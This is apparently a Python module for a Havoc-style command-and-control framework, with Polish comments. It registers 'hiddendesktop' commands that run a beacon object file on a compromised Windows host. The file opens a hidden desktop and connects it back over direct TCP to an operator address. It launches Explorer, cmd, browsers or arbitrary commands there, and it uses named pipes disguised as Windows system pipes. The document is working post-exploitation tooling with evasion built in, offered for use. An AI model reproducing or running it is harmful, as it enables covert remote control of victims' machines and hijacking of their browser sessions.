# hiddendesktop — loader Maelstrom. PyRun_SimpleString nie ma __file__.
# Import to moduł maelstrom (nie nazwa havoc). BOF na dysku nadal
# HiddenDesktop.x64.o — tak nazywa go Makefile.
from maelstrom import Demon, RegisterCommand, RegisterModule, Packer
import os
import random

# Override: export HD_BIN=/path/to/bin
HD_BIN = os.environ.get("HD_BIN", "")
HERE = ""
for _p in (
    HD_BIN,
    os.path.expanduser("~/github/hiddendesktop/bin"),
    os.path.expanduser("~/github/havoc-hiddendesktop/bin"),
    os.path.expanduser("~/tools/hiddendesktop/bin"),
    os.path.expanduser("~/tools/HiddenDesktop/bin"),
):
    if _p and os.path.isfile(os.path.join(_p, "HiddenDesktop.x64.o")):
        HERE = _p
        break
if not HERE:
    HERE = os.path.expanduser("~/github/havoc-hiddendesktop/bin")
_DESKTOP = {}

_PIPES = (
    "SapIServerPipes-1-5-5-0",
    "epmapper-",
    "atsvc-",
    "plugplay+",
    "srvsvc-1-5-5-0",
    "W32TIME_ALT_",
    "tapsrv_",
    "Printer_Spools_",
)


def _pipe():
    return "\\\\.\\pipe\\" + random.choice(_PIPES) + str(random.randint(1000, 9999))


def _desk():
    return "sbox_alternate_desktop_0x" + str(random.randint(1000, 9999))


def hidden_desktop(demonID, *param):
    demon = Demon(demonID)
    args = list(param)
    if len(args) < 2:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "Usage: hiddendesktop <server> <port> [desktop] [pipe]")
        return False
    server = args[0]
    try:
        port = int(args[1])
    except ValueError:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "invalid port")
        return False
    desk = args[2] if len(args) > 2 else _desk()
    pipe = args[3] if len(args) > 3 else _pipe()
    pid = int(demon.ProcessID)
    if pid <= 0 or pid > 32767:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "PID %d does not fit BOF short" % pid)
        return False

    obj = os.path.join(HERE, "HiddenDesktop.%s.o" % demon.ProcessArch)
    if not os.path.isfile(obj):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "missing BOF %s" % obj)
        return False

    # Bezpośredni TCP do okna operatora. rportfwd teamservera nie jest strumieniem w obie strony.
    TaskID = demon.ConsoleWrite(
        demon.CONSOLE_TASK,
        "hiddendesktop desktop=%s pipe=%s pid=%d  connect %s:%d (direct)" % (desk, pipe, pid, server, port),
    )

    packer = Packer()
    packer.addshort(pid)
    packer.addstr(pipe)
    packer.addstr(desk)
    packer.addshort(port)
    packer.addstr(server)
    _DESKTOP[demonID] = desk
    demon.InlineExecute(TaskID, "go", obj, packer.getbuffer(), False)
    return TaskID


def _launch(demonID, app, extra=None):
    demon = Demon(demonID)
    desk = _DESKTOP.get(demonID)
    if not desk:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "no desktop — run hiddendesktop first")
        return False
    obj = os.path.join(HERE, "%s.%s.o" % (app, demon.ProcessArch))
    if extra is not None:
        obj = os.path.join(HERE, "generic.%s.o" % demon.ProcessArch)
    if not os.path.isfile(obj):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "missing BOF %s" % obj)
        return False
    TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK, "hd-launch %s on %s" % (app, desk))
    packer = Packer()
    packer.addstr(desk)
    if extra is not None:
        cmd, _, rest = extra.partition(" ")
        packer.addstr(cmd)
        packer.addstr(rest if rest else "NA")
    demon.InlineExecute(TaskID, "go", obj, packer.getbuffer(), False)
    return TaskID


def hd_explorer(demonID, *param):
    return _launch(demonID, "explorer")


def hd_cmd(demonID, *param):
    return _launch(demonID, "cmd")


def hd_run(demonID, *param):
    return _launch(demonID, "run")


def hd_chrome(demonID, *param):
    return _launch(demonID, "chrome")


def hd_edge(demonID, *param):
    return _launch(demonID, "edge")


def hd_firefox(demonID, *param):
    return _launch(demonID, "firefox")


def hd_launch(demonID, *param):
    if not param:
        Demon(demonID).ConsoleWrite(Demon(demonID).CONSOLE_ERROR, "Usage: hiddendesktop launch <command> [args]")
        return False
    return _launch(demonID, "generic", extra=" ".join(param))


def hd_help(demonID, *param):
    # Samo `hiddendesktop` w C++ dokleja sub "help" (ConsoleInput, pętla modułu).
    # Bez tego suba gołe polecenie wpada w start i traktuje "help" jak adres.
    demon = Demon(demonID)
    demon.ConsoleWrite(
        demon.CONSOLE_INFO,
        "\n".join(
            [
                "hiddendesktop <server> <port> [desktop] [pipe]",
                "hiddendesktop start <server> <port> [desktop] [pipe]",
                "hiddendesktop explorer | cmd | run | chrome | edge | firefox",
                "hiddendesktop launch <command> [args]",
            ]
        ),
    )
    return True


# Drugi argument RegisterCommand to kolumna modułu.
# Pusty string = osobna linia Type=Command w głównym help (stąd siedem hd-launch*).
# "hiddendesktop" = główny help ma jeden wiersz Module, subs tylko po `help hiddendesktop`.
# Dispatcher: `hiddendesktop cmd` → argv[0] moduł, argv[1] sub, reszta do funkcji.
# Start bez sub zostaje na pustym module, więc `hiddendesktop <ip> <port>` działa jak wcześniej.
RegisterModule(
    "hiddendesktop",
    "Hidden desktop. hiddendesktop <ip> <port>, potem subs. help hiddendesktop",
    "",
    "start <server> <port> | explorer | cmd | run | chrome | edge | firefox | launch <command>",
    "hiddendesktop cmd",
    "",
)
RegisterCommand(hidden_desktop, "", "hiddendesktop", "Hidden desktop, direct TCP. Subs: help hiddendesktop", 0, "<server> <port> [desktop] [pipe]", "192.168.0.111 1337")
RegisterCommand(hidden_desktop, "hiddendesktop", "start", "Open desktop, direct TCP to operator", 0, "<server> <port> [desktop] [pipe]", "192.168.0.111 1337")
RegisterCommand(hd_explorer, "hiddendesktop", "explorer", "Explorer on hidden desktop", 0, "", "")
RegisterCommand(hd_cmd, "hiddendesktop", "cmd", "cmd on hidden desktop", 0, "", "")
RegisterCommand(hd_run, "hiddendesktop", "run", "Run dialog on hidden desktop", 0, "", "")
RegisterCommand(hd_chrome, "hiddendesktop", "chrome", "Chrome on hidden desktop", 0, "", "")
RegisterCommand(hd_edge, "hiddendesktop", "edge", "Edge on hidden desktop", 0, "", "")
RegisterCommand(hd_firefox, "hiddendesktop", "firefox", "Firefox on hidden desktop (-no-remote, empty profile)", 0, "", "")
RegisterCommand(hd_launch, "hiddendesktop", "launch", "Run command on hidden desktop", 0, "<command> [args]", "notepad")
RegisterCommand(hd_help, "hiddendesktop", "help", "List subs", 0, "", "")
